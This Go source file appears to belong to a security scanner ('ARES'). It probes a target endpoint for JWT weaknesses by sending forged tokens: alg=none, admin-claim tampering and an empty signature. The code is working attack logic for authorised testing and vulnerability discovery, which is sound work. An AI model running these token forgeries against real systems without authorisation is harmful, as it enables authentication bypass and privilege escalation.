// Package auth implements authentication-focused packs (JWT, OAuth).
package auth

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"strings"

	"github.com/pratik90908/ARES/internal/database"
	"github.com/pratik90908/ARES/internal/exchange"
	"github.com/pratik90908/ARES/internal/model"
	"github.com/pratik90908/ARES/internal/validate"
)

// Result compact pack output.
type Result struct {
	Pack        string         `json:"pack"`
	Target      string         `json:"target"`
	Interesting bool           `json:"interesting"`
	Class       string         `json:"class,omitempty"`
	Reason      string         `json:"reason"`
	Evidence    []string       `json:"evidence,omitempty"`
	Finding     *model.Finding `json:"finding,omitempty"`
	Compact     map[string]any `json:"compact"`
}

// RunJWT tests common JWT weaknesses: alg none, claim tamper, empty sig.
// token may be provided or extracted from Authorization header on identity capture.
func RunJWT(ctx context.Context, ex *exchange.Engine, db *database.DB, target, method, token, identityID string) (Result, error) {
	if method == "" {
		method = "GET"
	}
	res := Result{Pack: "auth.jwt", Target: target}
	if token == "" {
		// try capture to see if endpoint needs auth
		base, err := ex.Capture(ctx, method, target, "", map[string]string{}, identityID)
		if err != nil {
			return res, err
		}
		res.Evidence = append(res.Evidence, base.ID)
		res.Reason = "no JWT provided; pass --token 'eyJ...'"
		res.Compact = map[string]any{"interesting": false, "reason": res.Reason}
		return res, nil
	}

	parts := strings.Split(token, ".")
	if len(parts) < 2 {
		return res, fmt.Errorf("token does not look like JWT")
	}

	// Baseline: unauthenticated request — if public 200, JWT tests cannot prove bypass.
	baseNoAuth, baseErr := ex.Capture(ctx, method, target, "", map[string]string{}, "")
	if baseErr == nil {
		res.Evidence = append(res.Evidence, baseNoAuth.ID)
	}
	publicOK := baseErr == nil && baseNoAuth.StatusCode >= 200 && baseNoAuth.StatusCode < 300

	if publicOK {
		res.Reason = "endpoint returns 200 without auth; JWT forge tests inconclusive (public resource)"
		res.Compact = map[string]any{"interesting": false, "reason": res.Reason, "public": true}
		return res, nil
	}

	// 1) alg:none — only if unauth is rejected
	noneTok, err := forgeAlgNone(token)
	if err == nil {
		probe, err := ex.Capture(ctx, method, target, "", map[string]string{
			"Authorization": "Bearer " + noneTok,
		}, "")
		if err == nil {
			res.Evidence = append(res.Evidence, probe.ID)
			if probe.StatusCode >= 200 && probe.StatusCode < 300 {
				bad, _ := ex.Capture(ctx, method, target, "", map[string]string{
					"Authorization": "Bearer invalid.token.value",
				}, "")
				if bad.StatusCode == 401 || bad.StatusCode == 403 {
					res.Interesting = true
					res.Class = "jwt"
					res.Reason = "endpoint accepted alg=none JWT while rejecting garbage/unauth"
					return finishJWT(ctx, db, res, target, "alg none accepted")
				}
			}
		}
	}

	// 2) claim elevation: role/admin in payload
	elev, err := forgeClaim(token, map[string]any{"role": "admin", "admin": true, "isAdmin": true})
	if err == nil {
		probe, err := ex.Capture(ctx, method, target, "", map[string]string{
			"Authorization": "Bearer " + elev,
		}, "")
		if err == nil {
			res.Evidence = append(res.Evidence, probe.ID)
			// also try original
			orig, _ := ex.Capture(ctx, method, target, "", map[string]string{
				"Authorization": "Bearer " + token,
			}, "")
			if orig.ID != "" {
				res.Evidence = append(res.Evidence, orig.ID)
			}
			if probe.StatusCode >= 200 && probe.StatusCode < 300 &&
				(orig.StatusCode >= 200 && orig.StatusCode < 300) &&
				probe.BodyHash != orig.BodyHash {
				low := strings.ToLower(probe.BodyPreview)
				if strings.Contains(low, "admin") && !strings.Contains(strings.ToLower(orig.BodyPreview), "admin") {
					res.Interesting = true
					res.Class = "jwt"
					res.Reason = "tampered admin claims produced elevated response content"
					return finishJWT(ctx, db, res, target, "claim tamper")
				}
			}
		}
	}

	// 3) empty signature — require differential vs garbage (public already bailed out above)
	emptySig := parts[0] + "." + parts[1] + "."
	probe, err := ex.Capture(ctx, method, target, "", map[string]string{
		"Authorization": "Bearer " + emptySig,
	}, "")
	if err == nil {
		res.Evidence = append(res.Evidence, probe.ID)
		if probe.StatusCode >= 200 && probe.StatusCode < 300 {
			bad, _ := ex.Capture(ctx, method, target, "", map[string]string{
				"Authorization": "Bearer invalid.token.value",
			}, "")
			if bad.StatusCode == 401 || bad.StatusCode == 403 {
				res.Interesting = true
				res.Class = "jwt"
				res.Reason = "endpoint accepted JWT with empty signature while rejecting garbage"
				return finishJWT(ctx, db, res, target, "empty signature")
			}
		}
	}

	res.Reason = "no classic JWT weakness signal (alg none / claim elev / empty sig)"
	res.Compact = map[string]any{"interesting": false, "reason": res.Reason, "evidence": res.Evidence}
	return res, nil
}

func finishJWT(ctx context.Context, db *database.DB, res Result, target, kind string) (Result, error) {
	sig := validate.Signal{
		Class: "jwt", Pack: "auth.jwt",
		Tags:      []string{"auth", "jwt", "pack:auth.jwt", "confirmed"},
		Confirmed: true, Confidence: 0.85, Severity: "high",
		Target: target, Reason: res.Reason,
	}
	pr, _ := validate.Promote(ctx, db, sig,
		fmt.Sprintf("JWT weakness (%s) on %s", kind, target),
		"Broken JWT validation can allow authentication bypass or privilege escalation.",
		fmt.Sprintf("ares pack run auth.jwt --target %q --token <jwt>\nIssue: %s", target, kind),
		res.Evidence, validate.PromoteOpts{})
	if pr.Finding != nil {
		res.Finding = pr.Finding
	}
	res.Compact = map[string]any{"interesting": true, "class": "jwt", "reason": res.Reason, "kind": kind,
		"promoted": pr.Created, "impact": pr.Decision.Impact, "skipped": pr.Skipped}
	return res, nil
}

func forgeAlgNone(token string) (string, error) {
	parts := strings.Split(token, ".")
	if len(parts) < 2 {
		return "", fmt.Errorf("bad jwt")
	}
	hdrJSON, err := b64Decode(parts[0])
	if err != nil {
		return "", err
	}
	var hdr map[string]any
	if err := json.Unmarshal(hdrJSON, &hdr); err != nil {
		return "", err
	}
	hdr["alg"] = "none"
	// also try "None", "NONE" as separate caller — here none
	nb, _ := json.Marshal(hdr)
	newHdr := b64Encode(nb)
	// alg none often expects empty signature
	return newHdr + "." + parts[1] + ".", nil
}

func forgeClaim(token string, claims map[string]any) (string, error) {
	parts := strings.Split(token, ".")
	if len(parts) < 2 {
		return "", fmt.Errorf("bad jwt")
	}
	payloadJSON, err := b64Decode(parts[1])
	if err != nil {
		return "", err
	}
	var payload map[string]any
	if err := json.Unmarshal(payloadJSON, &payload); err != nil {
		return "", err
	}
	for k, v := range claims {
		payload[k] = v
	}
	pb, _ := json.Marshal(payload)
	newPay := b64Encode(pb)
	sig := ""
	if len(parts) > 2 {
		sig = parts[2]
	}
	return parts[0] + "." + newPay + "." + sig, nil
}

func b64Decode(s string) ([]byte, error) {
	// JWT uses raw URL encoding without padding
	if m := len(s) % 4; m != 0 {
		s += strings.Repeat("=", 4-m)
	}
	if b, err := base64.URLEncoding.DecodeString(s); err == nil {
		return b, nil
	}
	return base64.RawURLEncoding.DecodeString(strings.TrimRight(s, "="))
}

func b64Encode(b []byte) string {
	return strings.TrimRight(base64.URLEncoding.EncodeToString(b), "=")
}
